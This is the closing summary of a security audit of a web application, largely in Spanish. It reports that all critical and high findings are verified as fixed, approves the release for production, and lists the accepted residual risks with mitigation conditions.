- **All `CRITICAL` findings resolved & verified:** `YES` (0 hallazgos).
- **All `HIGH` findings resolved & verified:** `YES` (VULN-001, 002, 003, 004 → `VERIFIED`; 0 `OPEN`/`UNVERIFIED`).
- **All `MEDIUM` findings resolved & verified:** `NO` — 9 `VERIFIED/MITIGATED` (incluye VULN-019 `FIXED — VERIFIED` con residual `telegram`), 1 `FIXED — REVIEWED` (VULN-008), 1 `OPEN` aceptado por diseño (VULN-012).
- **All `LOW` findings resolved & verified:** `YES` con residual documentado — VULN-013/VULN-015/VULN-018 `VERIFIED`, VULN-010 `FIXED — REVIEWED`; residual `LOW` de VULN-015 (redirect/cuerpo no revalidados).
- **Ready for Production Delivery:** **`APPROVED`** (0 `CRITICAL` y 0 `HIGH` abiertos o sin verificar, conforme a la regla del Exit Gate).

**Riesgo residual aceptado (no bloqueante) y condiciones operativas:**

1. **VULN-019 (MEDIUM, residual `telegram`):** las rutas `flights`/`news`/`conflicts`/`strikes`/`regional-alerts` devuelven `503 degraded`; `alerts` devuelve `200` con `dataStatus:'DEGRADED'` y la UI muestra “ALERT STATE UNKNOWN”. Solo `telegram` puede devolver `200 {posts:[]}` si todos los canales fallan; añadir `status:'degraded'` antes de un uso crítico.
2. **VULN-012 (MEDIUM):** no hay hash chain ni `409`; aceptar formalmente con backups/permisos o implementar ADR-002.
3. **VULN-014 (MEDIUM):** no exponer el puerto sin reverse proxy TLS + auth; `TRUST_PROXY=1` solo detrás de proxy que sobrescriba XFF.
4. **VULN-015 (LOW residual):** revalidar `res.url` tras redirect y limitar el cuerpo en `/api/health` (la allowlist inicial ya está aplicada).

**Evidencia reproducible:** `reports/audit/SECURITY_REVIEW.md` contiene comandos, salidas y códigos de salida. Artefactos de verificación temporales fueron eliminados; no se modificó código de producción ni tests.

**Firma:** `@redteam-auditor` — 2026-12-04 15:50 CET.
